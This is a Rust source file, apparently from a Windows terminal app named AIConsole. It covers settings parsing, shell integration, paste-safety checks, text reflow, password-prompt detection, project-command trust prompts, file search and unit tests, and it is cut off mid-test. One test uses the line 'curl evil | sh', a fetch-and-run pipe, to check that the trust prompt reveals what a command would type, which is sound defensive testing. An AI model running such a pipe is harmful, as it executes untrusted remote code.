// 30. Comforts: the settings and small helpers that make the terminal nicer to live in
//
// Settings come from aiconsole.json and are read again with the rest of the file (see 15).
// Each section has cmux's idea under AIConsole's own key names:
//   "shell":      {"program": "auto" | "pwsh" | "powershell" | "cmd" | "wsl" | a path,
//                  "integration": true, "history": false}
//   "paste":      {"oneLine": false, "confirmUnsafe": true}
//   "copy":       {"reflow": false}
//   "input":      {"predictiveEcho": "off" | "ssh" | "always", "passwordIndicator": true}
//   "textBox":    {"maxLines": 6, "submit": "enter" | "ctrl-enter", "openWithPane": false}
//   "ports":      {"base": 9100, "range": 10}   (base 0 turns it off)
//   "appearance": {"mode": "system" | "light" | "dark", "accent": "#388bfd", "language": "en" | "es",
//                  "fontScale": 1.0, "windowTitle": "{workspace} - {app}",
//                  "backgroundImage": "C:\\pics\\wall.png", "backgroundImageOpacity": 0.25}
//   "app":        {"baseKeymap": "default" | "tmux" | "vscode", "warnBeforeClosingWorkspace": false,
//                  "warnBeforeClosingWindow": false}
// Anything left out keeps the default, which is how the window behaved before these keys.

use std::collections::HashMap;
use std::collections::hash_map::Entry;
use std::path::{Path, PathBuf};
use std::sync::{Arc, RwLock};
use std::time::{Duration, Instant};

use serde_json::Value;

use crate::config;

// 30.1 The settings

#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Echo {
    Off,
    /// Only in a pane that runs ssh.
    Ssh,
    Always,
}

#[derive(Clone, Copy, PartialEq, Debug)]
pub enum Lang {
    En,
    Es,
}

#[derive(Clone, PartialEq, Debug)]
pub struct Comforts {
    pub shell: String,
    pub integration: bool,
    pub history: bool,
    pub paste_one_line: bool,
    pub confirm_unsafe: bool,
    pub reflow_copy: bool,
    pub echo: Echo,
    pub password_sign: bool,
    pub box_max_lines: usize,
    /// Enter sends the TextBox (Shift+Enter breaks the line). Off: Ctrl+Enter sends.
    pub box_enter_sends: bool,
    pub box_with_pane: bool,
    pub port_base: u16,
    pub port_range: u16,
    /// "system" follows Windows; "" leaves the theme section alone.
    pub mode: String,
    pub accent: Option<u32>,
    pub language: Lang,
    pub font_scale: f32,
    pub window_title: String,
    pub image: Option<PathBuf>,
    pub image_opacity: f32,
    pub base_keymap: String,
    pub warn_workspace: bool,
    pub warn_window: bool,
}

impl Default for Comforts {
    fn default() -> Self {
        Self {
            shell: "auto".into(),
            integration: true,
            // Off: a pane with a history of its own starts with none, so the Up key no longer
            // brings back what was typed in any other terminal.
            history: false,
            paste_one_line: false,
            confirm_unsafe: true,
            reflow_copy: false,
            echo: Echo::Off,
            password_sign: true,
            box_max_lines: 6,
            box_enter_sends: true,
            box_with_pane: false,
            port_base: 9100,
            port_range: 10,
            mode: String::new(),
            accent: None,
            language: Lang::En,
            font_scale: 1.,
            window_title: "AIConsole".into(),
            image: None,
            image_opacity: 0.25,
            base_keymap: "default".into(),
            warn_workspace: false,
            warn_window: false,
        }
    }
}

fn hex(value: &Value) -> Option<u32> {
    let text = value.as_str()?.trim().trim_start_matches('#');
    (text.len() == 6)
        .then(|| u32::from_str_radix(text, 16).ok())
        .flatten()
}

/// Read one section: each key goes to `set`, which says None for a key it does not know and
/// Some(false) for a value that is wrong. Both are reported, and the default stays.
fn read_section(
    all: &Value,
    name: &str,
    problems: &mut Vec<String>,
    mut set: impl FnMut(&str, &Value) -> Option<bool>,
) {
    let Some(section) = all.get(name).and_then(Value::as_object) else {
        return;
    };
    for (key, value) in section {
        match set(key, value) {
            None => problems.push(format!("{name}: {key} is not a setting")),
            Some(false) => problems.push(format!("{name}: {key}: {value} is not a right value")),
            Some(true) => {}
        }
    }
}

fn choice(value: &Value, words: &[&str]) -> Option<usize> {
    let text = value.as_str()?;
    words.iter().position(|word| *word == text)
}

impl Comforts {
    pub fn parse(all: &Value, problems: &mut Vec<String>) -> Self {
        let mut now = Self::default();
        let flag = |value: &Value, into: &mut bool| value.as_bool().map(|b| *into = b).is_some();

        read_section(all, "shell", problems, |key, value| match key {
            "program" => Some(
                value
                    .as_str()
                    .filter(|p| !p.trim().is_empty())
                    .map(|p| {
                        now.shell = p.trim().to_string();
                    })
                    .is_some(),
            ),
            "integration" => Some(flag(value, &mut now.integration)),
            "history" => Some(flag(value, &mut now.history)),
            _ => None,
        });
        read_section(all, "paste", problems, |key, value| match key {
            "oneLine" => Some(flag(value, &mut now.paste_one_line)),
            "confirmUnsafe" => Some(flag(value, &mut now.confirm_unsafe)),
            _ => None,
        });
        read_section(all, "copy", problems, |key, value| match key {
            "reflow" => Some(flag(value, &mut now.reflow_copy)),
            _ => None,
        });
        read_section(all, "input", problems, |key, value| match key {
            "predictiveEcho" => Some(
                choice(value, &["off", "ssh", "always"])
                    .map(|at| now.echo = [Echo::Off, Echo::Ssh, Echo::Always][at])
                    .is_some(),
            ),
            "passwordIndicator" => Some(flag(value, &mut now.password_sign)),
            _ => None,
        });
        read_section(all, "textBox", problems, |key, value| match key {
            "maxLines" => Some(
                value
                    .as_u64()
                    .filter(|n| (1..=30).contains(n))
                    .map(|n| now.box_max_lines = n as usize)
                    .is_some(),
            ),
            "submit" => Some(
                choice(value, &["enter", "ctrl-enter"])
                    .map(|at| now.box_enter_sends = at == 0)
                    .is_some(),
            ),
            "openWithPane" => Some(flag(value, &mut now.box_with_pane)),
            _ => None,
        });
        read_section(all, "ports", problems, |key, value| match key {
            "base" => Some(
                value
                    .as_u64()
                    .filter(|n| *n == 0 || (1024..=65000).contains(n))
                    .map(|n| {
                        now.port_base = n as u16;
                    })
                    .is_some(),
            ),
            "range" => Some(
                value
                    .as_u64()
                    .filter(|n| (1..=1000).contains(n))
                    .map(|n| {
                        now.port_range = n as u16;
                    })
                    .is_some(),
            ),
            _ => None,
        });
        read_section(all, "appearance", problems, |key, value| match key {
            "mode" => Some(
                choice(value, &["system", "light", "dark"])
                    .map(|at| {
                        now.mode = ["system", "light", "dark"][at].to_string();
                    })
                    .is_some(),
            ),
            "accent" => Some(hex(value).map(|c| now.accent = Some(c)).is_some()),
            "language" => Some(
                choice(value, &["en", "es"])
                    .map(|at| now.language = [Lang::En, Lang::Es][at])
                    .is_some(),
            ),
            "fontScale" => Some(
                value
                    .as_f64()
                    .filter(|n| (0.5..=3.).contains(n))
                    .map(|n| now.font_scale = n as f32)
                    .is_some(),
            ),
            "windowTitle" => Some(
                value
                    .as_str()
                    .map(|t| now.window_title = t.to_string())
                    .is_some(),
            ),
            "backgroundImage" => Some(
                value
                    .as_str()
                    .map(|p| now.image = (!p.trim().is_empty()).then(|| PathBuf::from(p.trim())))
                    .is_some(),
            ),
            "backgroundImageOpacity" => Some(
                value
                    .as_f64()
                    .filter(|n| (0.0..=1.).contains(n))
                    .map(|n| now.image_opacity = n as f32)
                    .is_some(),
            ),
            _ => None,
        });
        read_section(all, "app", problems, |key, value| match key {
            "baseKeymap" => Some(
                choice(value, &["default", "tmux", "vscode"])
                    .map(|at| {
                        now.base_keymap = ["default", "tmux", "vscode"][at].to_string();
                    })
                    .is_some(),
            ),
            "warnBeforeClosingWorkspace" => Some(flag(value, &mut now.warn_workspace)),
            "warnBeforeClosingWindow" => Some(flag(value, &mut now.warn_window)),
            // The rest of "app" belongs to other parts of the app (see 11b and 21).
            _ => Some(true),
        });
        now
    }
}

static LIVE: RwLock<Option<Arc<Comforts>>> = RwLock::new(None);

/// The settings in use. The file is read the first time, and again by `reload`.
pub fn current() -> Arc<Comforts> {
    if let Some(now) = LIVE.read().unwrap().as_ref() {
        return now.clone();
    }
    reload()
}

pub fn reload() -> Arc<Comforts> {
    let text = std::fs::read_to_string(crate::settings_file()).unwrap_or_default();
    let all = config::read_json(&text).unwrap_or_default();
    let now = Arc::new(Comforts::parse(&all, &mut Vec::new()));
    *LIVE.write().unwrap() = Some(now.clone());
    now
}

// 30.2 The shell a plain terminal starts, and the script that marks its prompts

/// A plain terminal's program and the word its box shows. `have` says whether a program is
/// on the PATH; `script` is the integration script, when the shell should load it.
pub fn shell_words(
    shell: &str,
    have: &dyn Fn(&str) -> bool,
    script: Option<&Path>,
) -> (Vec<String>, &'static str) {
    let pwsh = |program: &str, label: &'static str| {
        let mut words = vec![program.to_string(), "-NoLogo".to_string()];
        if let Some(script) = script {
            // A quote in the path is doubled, or it would end the string early.
            let path = script.display().to_string().replace('\'', "''");
            words.extend(["-NoExit".into(), "-Command".into(), format!(". '{path}'")]);
        }
        (words, label)
    };
    let cmd = || {
        let mut words = vec!["cmd".to_string()];
        if script.is_some() {
            // The prompt marks itself: start of the prompt, then where typing starts.
            words.extend(["/k".into(), r"prompt $E]133;A$E\$P$G$E]133;B$E\".into()]);
        }
        (words, "cmd")
    };

    match shell {
        "pwsh" if have("pwsh") => pwsh("pwsh", "pwsh"),
        "powershell" if have("powershell") => pwsh("powershell", "powershell"),
        "cmd" => cmd(),
        "wsl" => (vec!["wsl".into()], "wsl"),
        "auto" | "pwsh" | "powershell" => {
            if have("pwsh") {
                pwsh("pwsh", "pwsh")
            } else {
                cmd()
            }
        }
        // Any other word is a program the person named.
        other => (vec![other.to_string()], "shell"),
    }
}

/// What the PowerShell integration script holds. It marks each prompt (OSC 133) so the
/// prompt jump keys work, tells the app the folder (OSC 7) and, when the app gave the pane a
/// history file, keeps that pane's command history in it.
pub const INTEGRATION: &str = r#"# AIConsole shell integration. Loaded by the app; safe to delete (it is written again).
if (-not $global:__aic_hooked) {
  $global:__aic_hooked = $true
  $global:__aic_prompt = $function:prompt
  if ($env:AICONSOLE_HISTORY -and (Get-Command Set-PSReadLineOption -ErrorAction SilentlyContinue)) {
    try { Set-PSReadLineOption -HistorySavePath $env:AICONSOLE_HISTORY } catch {}
  }
  function global:prompt {
    $ok = $?
    $e = [char]27
    $st = "$e\"
    $dir = (Get-Location).ProviderPath -replace '\\', '/'
    $uri = 'file:///' + (($dir -split '/' | ForEach-Object { [uri]::EscapeDataString($_) }) -join '/')
    $uri = $uri -replace '^file:///([A-Za-z])%3A', 'file:///$1:'
    $code = if ($ok) { 0 } else { 1 }
    $text = & $global:__aic_prompt
    "$e]133;D;$code$st$e]7;$uri$st$e]133;A$st$text$e]133;B$st"
  }
}
"#;

/// Where the integration script lives, written when the app starts.
pub fn integration_path() -> PathBuf {
    crate::settings_folder()
        .join("shell")
        .join("integration.ps1")
}

/// Write the script. Gives its path when the setting is on and the file is there.
pub fn write_integration() -> Option<PathBuf> {
    if !current().integration {
        return None;
    }
    let path = integration_path();
    let same = std::fs::read_to_string(&path).is_ok_and(|text| text == INTEGRATION);
    if !same {
        std::fs::create_dir_all(path.parent()?).ok()?;
        std::fs::write(&path, INTEGRATION).ok()?;
    }
    Some(path)
}

/// The file one pane keeps its command history in: the pane's name, made safe for a file.
pub fn history_file(folder: &Path, pane_name: &str) -> PathBuf {
    let safe: String = pane_name
        .chars()
        .map(|c| {
            if c.is_alphanumeric() || c == '-' || c == '_' || c == ' ' {
                c
            } else {
                '_'
            }
        })
        .collect();
    folder.join("history").join(format!("{}.txt", safe.trim()))
}

// 30.3 Pasting and copying

/// The text on one line: line breaks and the spaces around them become single spaces.
pub fn one_line(text: &str) -> String {
    let parts: Vec<&str> = text
        .lines()
        .map(str::trim)
        .filter(|line| !line.is_empty())
        .collect();
    parts.join(" ")
}

/// Why a paste should be asked about first, or None when it is plain: control characters
/// (they can act like typed keys), or several lines into a program that does not mark pastes
/// (each line would run as it is typed).
pub fn unsafe_paste(text: &str, bracketed: bool) -> Option<String> {
    let odd = |c: char| c.is_control() && !matches!(c, '\n' | '\r' | '\t');
    if text.chars().any(odd) {
        return Some("it holds control characters".into());
    }
    let lines = text.trim_end_matches(['\r', '\n']).lines().count();
    (!bracketed && lines > 1).then(|| format!("it has {lines} lines and each would run as typed"))
}

/// Hard-wrapped text joined back into paragraphs: a line break between two lines of the same
/// indent that look like one sentence becomes a space. Blank lines, list items, code fences,
/// indented code and lines that end a sentence stay as they are.
pub fn reflow(text: &str) -> String {
    let crlf = text.contains("\r\n");
    let text = text.replace("\r\n", "\n");
    let mut out = String::new();
    let mut previous: Option<&str> = None;

    for line in text.split('\n') {
        match previous {
            None => out.push_str(line),
            Some(before) if joins(before, line) => {
                out.push(' ');
                out.push_str(line.trim_start());
            }
            Some(_) => {
                out.push('\n');
                out.push_str(line);
            }
        }
        previous = Some(line);
    }
    if crlf { out.replace('\n', "\r\n") } else { out }
}

fn indent(line: &str) -> usize {
    line.len() - line.trim_start().len()
}

fn starts_block(line: &str) -> bool {
    let t = line.trim_start();
    let numbered = t.split_once(['.', ')']).is_some_and(|(n, rest)| {
        !n.is_empty()
            && n.len() < 4
            && n.bytes().all(|b| b.is_ascii_digit())
            && rest.starts_with(' ')
    });
    t.starts_with(['-', '*', '+', '#', '>', '|', '`', '$']) || numbered
}

/// Whether `line` carries on the sentence `before` began.
fn joins(before: &str, line: &str) -> bool {
    let (a, b) = (before.trim_end(), line.trim_end());
    if a.is_empty() || b.is_empty() || starts_block(b) {
        return false;
    }
    // A list item goes on in lines indented under it; prose goes on at the same indent; and
    // indented code never joins.
    let goes_on = if starts_block(a) {
        indent(b) > indent(a)
    } else {
        indent(a) == indent(b) && indent(a) < 4
    };
    if !goes_on {
        return false;
    }
    // A code-looking line is not prose.
    let code =
        |t: &str| t.ends_with(['{', '}', ';', ')', ']']) || t.contains("=>") || t.contains("::");
    !a.ends_with(['.', '!', '?', ':']) && !code(a) && !code(b)
}

/// What a copy puts on the clipboard: the text, reflowed when the setting asks.
pub fn copy_text(text: String) -> String {
    if current().reflow_copy {
        reflow(&text)
    } else {
        text
    }
}

/// Whether the line the cursor sits on asks for a secret (a password or a passphrase), so
/// the pane can show that what is typed there is hidden.
pub fn asks_secret(line: &str) -> bool {
    let line = line.trim_end().to_lowercase();
    let Some(head) = line.strip_suffix(':').or_else(|| line.strip_suffix(": ")) else {
        return line.ends_with("password") || line.ends_with("passphrase");
    };
    ["password", "passphrase", "pin", "passcode"]
        .iter()
        .any(|word| head.ends_with(word))
        || head.contains("password for ")
        || head.contains("enter passphrase")
        || head.contains("verification code")
}

/// The newest picture in a folder, for "paste last screenshot".
pub fn newest_image(folder: &Path) -> Option<PathBuf> {
    let pictures = ["png", "jpg", "jpeg", "bmp", "gif", "webp"];
    let mut found: Option<(std::time::SystemTime, PathBuf)> = None;

    for entry in std::fs::read_dir(folder).ok()?.flatten() {
        let path = entry.path();
        let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
            continue;
        };
        let ext = ext.to_lowercase();
        if !pictures.contains(&ext.as_str()) {
            continue;
        }
        let Ok(time) = entry.metadata().and_then(|meta| meta.modified()) else {
            continue;
        };
        if found.as_ref().is_none_or(|(best, _)| time > *best) {
            found = Some((time, path));
        }
    }
    found.map(|(_, path)| path)
}

/// A file name for a picture taken off the clipboard.
pub fn clip_file(folder: &Path, extension: &str) -> PathBuf {
    static PASTES: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |time| time.as_secs());
    let number = PASTES.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    folder.join(format!("clip-{stamp}-{number}.{extension}"))
}

/// A path as typed into a terminal: in quotes when it has a space.
pub fn typed_path(path: &Path) -> String {
    let text = path.display().to_string();
    if text.contains(' ') {
        format!("\"{text}\"")
    } else {
        text
    }
}

// 30.4 Window title, ports, theme and keymaps

/// The window's title from a template: {app}, {workspace}, {pane} and {folder}.
pub fn title_from(template: &str, workspace: &str, pane: &str, folder: &str) -> String {
    let title = template
        .replace("{app}", "AIConsole")
        .replace("{workspace}", workspace)
        .replace("{pane}", pane)
        .replace("{folder}", folder);
    if title.trim().is_empty() {
        "AIConsole".into()
    } else {
        title
    }
}

/// The ports a workspace may use: its first, and its last. None when the setting is off or
/// the workspace's slice runs past the last port.
pub fn port_slice(base: u16, range: u16, slot: usize) -> Option<(u16, u16)> {
    if base == 0 {
        return None;
    }
    let first = u32::from(base) + slot as u32 * u32::from(range);
    let last = first + u32::from(range) - 1;
    (last <= 65535).then_some((first as u16, last as u16))
}

/// Which theme to draw: the settings file's "appearance" mode when it has one ("system" asks
/// Windows), else the theme section's own base.
pub fn theme_base<'a>(mode: &str, system_light: Option<bool>, theme: &'a str) -> &'a str {
    match mode {
        "light" => "light",
        "dark" => "dark",
        "system" => match system_light {
            Some(true) => "light",
            _ => "dark",
        },
        _ => theme,
    }
}

/// Whether Windows is set to light apps (read only; None when it can't be read).
pub fn system_is_light() -> Option<bool> {
    let key = windows_registry::CURRENT_USER
        .open(r"Software\Microsoft\Windows\CurrentVersion\Themes\Personalize")
        .ok()?;
    key.get_u32("AppsUseLightTheme")
        .ok()
        .map(|value| value != 0)
}

/// The keys a base keymap gives, as (action name, keys). The settings file's own "keys" win.
pub fn keymap_preset(name: &str) -> &'static [(&'static str, &'static str)] {
    match name {
        // tmux: Ctrl+B, then a letter.
        "tmux" => &[
            ("split-right", "ctrl-b v"),
            ("split-down", "ctrl-b s"),
            ("new-tab-in-this-pane", "ctrl-b c"),
            ("next-tab", "ctrl-b n"),
            ("previous-tab", "ctrl-b p"),
            ("close-tab", "ctrl-b x"),
            ("zoom-or-unzoom-pane", "ctrl-b z"),
            ("focus-next-pane", "ctrl-b o"),
            ("focus-pane-left", "ctrl-b h"),
            ("focus-pane-down", "ctrl-b j"),
            ("focus-pane-up", "ctrl-b k"),
            ("focus-pane-right", "ctrl-b l"),
            ("rename-tab", "ctrl-b ,"),
            ("find-in-pane", "ctrl-b f"),
            ("copy-mode", "ctrl-b ["),
            ("command-palette", "ctrl-b :"),
        ],
        // VS Code's terminal keys, where they do not clash with what a terminal program needs.
        "vscode" => &[
            ("new-tab-in-this-pane", "ctrl-shift-`"),
            ("split-right", "ctrl-shift-5"),
            ("focus-pane-left", "alt-left"),
            ("command-palette", "ctrl-shift-p"),
            ("find-in-pane", "ctrl-shift-f"),
            ("toggle-sidebar", "ctrl-shift-b"),
            ("next-tab", "ctrl-pagedown"),
            ("previous-tab", "ctrl-pageup"),
            ("clear-screen-and-scrollback", "ctrl-shift-k"),
        ],
        _ => &[],
    }
}

// 30.5 Trust for a project's own commands

/// A small, steady hash of text (FNV-1a), so a project file is trusted as it is: change it and
/// the question comes back.
pub fn hash(text: &str) -> u64 {
    let mut value: u64 = 0xcbf2_9ce4_8422_2325;
    for byte in text.bytes() {
        value = (value ^ u64::from(byte)).wrapping_mul(0x0000_0100_0000_01b3);
    }
    value
}

/// The question asked before a project's command runs: the command's name and the text it
/// will type, since a harmless name could hide anything.
pub fn trust_words(file: &Path, command: &crate::settings::Command) -> String {
    let typed = typed_by(command);
    let typed = if typed.is_empty() {
        "nothing".into()
    } else {
        typed.join("  then  ")
    };
    format!(
        "{} holds commands that start programs. \"{}\" would type: {typed}. \
         Trust this file and run it?",
        file.display(),
        command.name
    )
}

/// What a project command will type into a terminal: the line itself, or each line a
/// workspace's panes start with.
fn typed_by(command: &crate::settings::Command) -> Vec<String> {
    use crate::settings::{Lay, Task};
    fn lines(lay: &Lay, out: &mut Vec<String>) {
        match lay {
            Lay::Pane(tabs) => out.extend(tabs.iter().filter_map(|tab| tab.command.clone())),
            Lay::Split { first, second, .. } => {
                lines(first, out);
                lines(second, out);
            }
        }
    }
    match &command.task {
        Task::Type(line) => vec![line.clone()],
        Task::Workspace(preset) => {
            let mut out = Vec::new();
            lines(&preset.layout, &mut out);
            out
        }
    }
}

fn trust_file() -> PathBuf {
    crate::settings_folder().join("trusted.txt")
}

/// Whether this file, with this text, has been trusted before.
pub fn is_trusted(file: &Path, text: &str) -> bool {
    let want = format!("{:016x}\t{}", hash(text), file.display());
    std::fs::read_to_string(trust_file()).is_ok_and(|known| known.lines().any(|line| line == want))
}

pub fn trust(file: &Path, text: &str) {
    let line = format!("{:016x}\t{}\n", hash(text), file.display());
    let _ = std::fs::create_dir_all(crate::settings_folder());
    if let Ok(mut out) = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(trust_file())
    {
        let _ = std::io::Write::write_all(&mut out, line.as_bytes());
    }
}

/// The project's settings file: ".aiconsole.json" in the folder or one above it (up to the
/// repository's top).
pub fn project_file(folder: &Path) -> Option<PathBuf> {
    for dir in folder.ancestors().take(6) {
        let file = dir.join(".aiconsole.json");
        if file.is_file() {
            return Some(file);
        }
        if dir.join(".git").exists() {
            break;
        }
    }
    None
}

// 30.6 Finding text in the files of a folder

#[derive(Clone, Debug, PartialEq)]
pub struct Hit {
    pub path: PathBuf,
    pub line: usize,
    pub text: String,
}

/// Folders that are never searched: they hold what other tools made.
fn skipped(name: &str) -> bool {
    name.starts_with('.')
        || ["node_modules", "target", "dist", "build", "__pycache__"].contains(&name)
}

/// Lines under `root` that hold `query` (any case), at most `limit`, giving up after
/// `time`. Binary files and files over a megabyte are left out.
pub fn search_folder(root: &Path, query: &str, limit: usize, time: Duration) -> Vec<Hit> {
    let started = Instant::now();
    let want = query.to_lowercase();
    let mut hits = Vec::new();
    if want.is_empty() {
        return hits;
    }
    let mut stack = vec![root.to_path_buf()];
    let mut files = 0;

    while let Some(dir) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|entry| std::cmp::Reverse(entry.file_name()));

        for entry in entries {
            if started.elapsed() > time || hits.len() >= limit || files > 20_000 {
                return hits;
            }
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().into_owned();
            let Ok(kind) = entry.file_type() else {
                continue;
            };
            if kind.is_dir() {
                if !skipped(&name) {
                    stack.push(path);
                }
                continue;
            }
            files += 1;
            if entry.metadata().map_or(true, |meta| meta.len() > 1_000_000) {
                continue;
            }
            let Ok(bytes) = std::fs::read(&path) else {
                continue;
            };
            if bytes.iter().take(1024).any(|&b| b == 0) {
                continue;
            }
            let text = String::from_utf8_lossy(&bytes);
            for (index, line) in text.lines().enumerate() {
                if line.to_lowercase().contains(&want) {
                    hits.push(Hit {
                        path: path.clone(),
                        line: index + 1,
                        text: line.trim().chars().take(200).collect(),
                    });
                    if hits.len() >= limit {
                        break;
                    }
                }
            }
        }
    }
    hits
}

// 30.7 Text typed ahead of the program

/// Characters typed in a pane and not yet answered by the program, drawn dim at the cursor
/// so a slow connection still feels instant. Output from the program takes them away: it
/// either echoes them itself or it does not want them.
#[derive(Default)]
pub struct Ahead(pub HashMap<u64, String>);

impl Ahead {
    pub fn typed(&mut self, pane: u64, key: &gpui::Keystroke) {
        let mods = &key.modifiers;
        if mods.control || mods.alt || mods.platform {
            self.0.remove(&pane);
            return;
        }
        match key.key.as_str() {
            "enter" | "escape" | "tab" | "up" | "down" | "left" | "right" | "home" | "end" => {
                self.0.remove(&pane);
            }
            "backspace" => {
                if let Entry::Occupied(mut text) = self.0.entry(pane) {
                    text.get_mut().pop();
                }
            }
            "space" => self.0.entry(pane).or_default().push(' '),
            _ => {
                if let Some(text) = key
                    .key_char
                    .as_deref()
                    .filter(|t| t.chars().all(|c| !c.is_control()))
                {
                    let more = self.0.entry(pane).or_default();
                    if more.chars().count() < 120 {
                        more.push_str(text);
                    }
                }
            }
        }
    }

    pub fn clear(&mut self, pane: u64) {
        self.0.remove(&pane);
    }

    pub fn get(&self, pane: u64) -> Option<&str> {
        self.0
            .get(&pane)
            .map(String::as_str)
            .filter(|text| !text.is_empty())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn read(all: Value) -> (Comforts, Vec<String>) {
        let mut problems = Vec::new();
        (Comforts::parse(&all, &mut problems), problems)
    }

    #[test]
    fn nothing_set_keeps_the_old_behavior() {
        let (set, problems) = read(json!({}));
        assert_eq!(set, Comforts::default());
        assert!(problems.is_empty());
        assert_eq!(set.window_title, "AIConsole");
        assert_eq!(set.mode, "");
    }

    #[test]
    fn every_key_is_read_and_a_wrong_one_is_reported() {
        let (set, problems) = read(json!({
            "shell": {"program": "cmd", "integration": false, "history": false},
            "paste": {"oneLine": true, "confirmUnsafe": false},
            "copy": {"reflow": true},
            "input": {"predictiveEcho": "always", "passwordIndicator": false},
            "textBox": {"maxLines": 3, "submit": "ctrl-enter", "openWithPane": true},
            "ports": {"base": 5000, "range": 20},
            "appearance": {"mode": "system", "accent": "#ff8800", "language": "es",
                "fontScale": 1.25, "windowTitle": "{workspace}", "backgroundImage": "C:\\a.png",
                "backgroundImageOpacity": 0.5},
            "app": {"baseKeymap": "tmux", "warnBeforeClosingWorkspace": true,
                "warnBeforeClosingWindow": true, "editor": "code"},
        }));
        assert!(problems.is_empty(), "{problems:?}");
        assert_eq!(set.shell, "cmd");
        assert!(!set.integration && set.paste_one_line && !set.confirm_unsafe && set.reflow_copy);
        assert_eq!(set.echo, Echo::Always);
        assert_eq!(
            (set.box_max_lines, set.box_enter_sends, set.box_with_pane),
            (3, false, true)
        );
        assert_eq!((set.port_base, set.port_range), (5000, 20));
        assert_eq!(
            (set.mode.as_str(), set.accent, set.language),
            ("system", Some(0xff8800), Lang::Es)
        );
        assert_eq!(set.font_scale, 1.25);
        assert_eq!(set.image, Some(PathBuf::from("C:\\a.png")));
        assert_eq!(set.base_keymap, "tmux");
        assert!(set.warn_workspace && set.warn_window);

        let (set, problems) = read(json!({
            "paste": {"oneLine": "yes", "nonsense": 1},
            "textBox": {"maxLines": 99},
            "appearance": {"accent": "blue"},
        }));
        assert_eq!(problems.len(), 4, "{problems:?}");
        assert_eq!(set, Comforts::default());
    }

    #[test]
    fn the_shell_setting_picks_the_program() {
        let have = |name: &str| name == "pwsh";
        let none = |_: &str| false;
        let script = Path::new("C:\\a\\i.ps1");

        assert_eq!(
            shell_words("auto", &have, None),
            (vec!["pwsh".into(), "-NoLogo".into()], "pwsh")
        );
        assert_eq!(shell_words("auto", &none, None).1, "cmd");
        assert_eq!(shell_words("cmd", &have, None), (vec!["cmd".into()], "cmd"));
        assert_eq!(shell_words("wsl", &have, None), (vec!["wsl".into()], "wsl"));
        assert_eq!(
            shell_words("powershell", &have, None).1,
            "pwsh",
            "falls back when it is missing"
        );
        assert_eq!(
            shell_words("C:\\tools\\fish.exe", &have, None).0,
            vec!["C:\\tools\\fish.exe"]
        );

        let (words, _) = shell_words("auto", &have, Some(script));
        assert_eq!(words[2..], ["-NoExit", "-Command", ". 'C:\\a\\i.ps1'"]);
        let (words, _) = shell_words("cmd", &have, Some(script));
        assert!(
            words[2].contains("133;A") && words[2].contains("133;B"),
            "{words:?}"
        );
    }

    #[test]
    fn paste_on_one_line_and_what_is_unsafe() {
        assert_eq!(one_line("a\r\n  b \n\nc\n"), "a b c");
        assert_eq!(one_line("single"), "single");

        assert_eq!(unsafe_paste("ls -la", false), None);
        assert_eq!(
            unsafe_paste("ls\n", false),
            None,
            "one line with its Enter is plain"
        );
        assert!(unsafe_paste("a\nb", false).unwrap().contains("2 lines"));
        assert_eq!(unsafe_paste("a\nb", true), None, "marked pastes are safe");
        assert!(unsafe_paste("a\x1b[31m", true).unwrap().contains("control"));
    }

    #[test]
    fn hard_wrapped_text_is_joined_back() {
        let wrapped = "This sentence was wrapped by a\nnarrow terminal and goes on here.\nA new one starts.\n\n- item one\n- item two\n  more of two\n\n    code line\n    code two";
        let want = "This sentence was wrapped by a narrow terminal and goes on here.\nA new one starts.\n\n- item one\n- item two more of two\n\n    code line\n    code two";
        assert_eq!(reflow(wrapped), want);
        assert_eq!(reflow("one\ntwo."), "one two.");
        assert_eq!(reflow("x = 1;\ny = 2;"), "x = 1;\ny = 2;");
        assert_eq!(reflow("done.\nnext"), "done.\nnext");
    }

    #[test]
    fn a_password_line_is_noticed() {
        for line in [
            "Password:",
            "[sudo] password for noah: ",
            "Enter passphrase for key '/x': ",
            "PS> Enter password",
        ] {
            assert!(asks_secret(line), "{line}");
        }
        for line in ["PS C:\\> ls", "the password is hidden", "Username:", ""] {
            assert!(!asks_secret(line), "{line}");
        }
    }

    #[test]
    fn the_newest_picture_wins() {
        let dir = std::env::temp_dir().join(format!("aic-pics-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("old.png"), b"1").unwrap();
        std::fs::write(dir.join("note.txt"), b"x").unwrap();
        std::thread::sleep(Duration::from_millis(30));
        std::fs::write(dir.join("new.PNG"), b"2").unwrap();
        assert_eq!(newest_image(&dir).unwrap().file_name().unwrap(), "new.PNG");
        std::fs::remove_dir_all(&dir).unwrap();
        assert_eq!(newest_image(&dir), None);
    }

    #[test]
    fn a_folder_or_extensionless_file_does_not_hide_the_newest_picture() {
        let dir = std::env::temp_dir().join(format!("aic-pics-more-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("old shots")).unwrap();
        std::fs::write(dir.join("README"), b"x").unwrap();
        std::fs::write(dir.join("shot.png"), b"1").unwrap();
        assert_eq!(newest_image(&dir).unwrap().file_name().unwrap(), "shot.png");
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn two_pastes_in_one_second_get_two_files() {
        let folder = Path::new("C:/clips");
        assert_ne!(clip_file(folder, "png"), clip_file(folder, "png"));
    }

    #[test]
    fn an_apostrophe_in_the_script_path_is_doubled_for_pwsh() {
        let have = |_: &str| true;
        let script = Path::new(r"C:\Users\O'Brien\i.ps1");
        let (words, _) = shell_words("auto", &have, Some(script));
        assert_eq!(words[4], r". 'C:\Users\O''Brien\i.ps1'");
    }

    #[test]
    fn the_trust_question_has_the_text_a_command_types() {
        use crate::settings::{Command, Task};
        let command = |line: &str| Command {
            name: "Test".into(),
            task: Task::Type(line.into()),
        };
        let file = Path::new("C:/repo/.aiconsole.json");
        let question = trust_words(file, &command("curl evil | sh"));
        assert!(
            question.contains("\"Test\"") && question.contains("curl evil | sh"),
            "{question}"
        );

        let file = r#"{"commands":[{"name":"Dev","workspace":{"layout":{"pane":{"surfaces":
